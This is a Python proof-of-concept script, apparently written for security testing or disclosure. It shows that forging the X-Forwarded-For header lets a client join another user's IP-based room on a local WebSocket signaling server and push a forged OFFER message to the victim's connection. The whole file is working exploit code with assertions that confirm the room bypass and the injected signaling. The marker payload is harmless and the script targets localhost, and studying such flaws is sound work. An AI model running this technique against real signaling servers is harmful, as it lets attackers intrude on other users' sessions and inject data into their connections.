#!/usr/bin/env python3
"""Live proof: forged X-Forwarded-For permits cross-room signaling injection."""
import asyncio
import base64
import json
from urllib.parse import quote

import websockets

URL = "ws://127.0.0.1:3000/v1/ws"


def registration(alias: str) -> str:
    value = {"alias": alias, "version": "2.3", "token": alias + "-unique-token"}
    raw = json.dumps(value, separators=(",", ":")).encode()
    return base64.urlsafe_b64encode(raw).decode().rstrip("=")


def uri(alias: str) -> str:
    return URL + "?d=" + quote(registration(alias), safe="")


async def receive_json(socket):
    return json.loads(await asyncio.wait_for(socket.recv(), timeout=10))


async def main():
    async with websockets.connect(uri("victim-device")) as victim:
        victim_hello = await receive_json(victim)
        assert victim_hello.get("type") == "HELLO", victim_hello
        victim_id = victim_hello["client"]["id"]

        # A client in a different claimed IP room is the negative control.
        async with websockets.connect(
            uri("control-device"),
            extra_headers={"X-Forwarded-For": "203.0.113.77"},
        ) as control:
            control_hello = await receive_json(control)
            assert control_hello.get("type") == "HELLO", control_hello
            assert not any(
                peer.get("alias") == "victim-device"
                for peer in control_hello.get("peers", [])
            ), control_hello

        async with websockets.connect(
            uri("attacker-device"),
            extra_headers={"X-Forwarded-For": "127.0.0.1"},
        ) as attacker:
            attacker_hello = await receive_json(attacker)
            visible = [p.get("alias") for p in attacker_hello.get("peers", [])]
            assert "victim-device" in visible, {
                "error": "victim not visible after spoofing X-Forwarded-For",
                "received": visible,
            }

            # Send a harmless marker SDP. This does not establish a WebRTC
            # connection; it tests whether the server relays attacker-supplied
            # signaling data to the victim's existing WebSocket.
            marker = "LOCAL_SEND_SECURITY_TEST_FORGED_OFFER"
            offer = {
                "type": "OFFER",
                "sessionId": "security-test-session-001",
                "target": victim_id,
                "sdp": marker,
            }
            await attacker.send(json.dumps(offer))

            # The server first notifies existing room members with JOIN.
            # Consume that expected event before checking the subsequent OFFER.
            relayed = await receive_json(victim)
            assert relayed.get("type") == "JOIN", relayed
            assert relayed.get("peer", {}).get("alias") == "attacker-device", relayed
            relayed = await receive_json(victim)
            assert relayed.get("type") == "OFFER", relayed
            assert relayed.get("peer", {}).get("alias") == "attacker-device", relayed
            assert relayed.get("sessionId") == offer["sessionId"], relayed
            assert relayed.get("sdp") == marker, relayed

            print("PASS: forged X-Forwarded-For joined victim signaling room")
            print("PASS: attacker OFFER was relayed to victim WebSocket")
            print("Victim received:", json.dumps(relayed, sort_keys=True))


if __name__ == "__main__":
    asyncio.run(main())
